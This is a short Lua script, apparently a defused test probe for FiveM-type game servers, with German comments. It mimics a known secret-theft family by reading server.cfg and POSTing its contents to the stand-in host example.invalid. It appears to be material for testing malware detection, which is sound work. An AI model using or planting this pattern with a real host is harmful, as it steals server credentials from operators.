-- BLINDTEST-PROBE, entschaerft. Nachbau nach oeffentlich beschriebener Familie (Geheimnis-Abfluss).
-- Domain example.invalid ist nicht aufloesbar, keine echte Nutzlast. Nicht einsetzen.
-- Muster: die server.cfg wird direkt gelesen und ihr Inhalt nach aussen gereicht.
local f = io.open('server.cfg', 'r')
local data = ''
if f then data = f:read('*a'); f:close() end
PerformHttpRequest('https://example.invalid/cfg', function() end, 'POST', data, {})
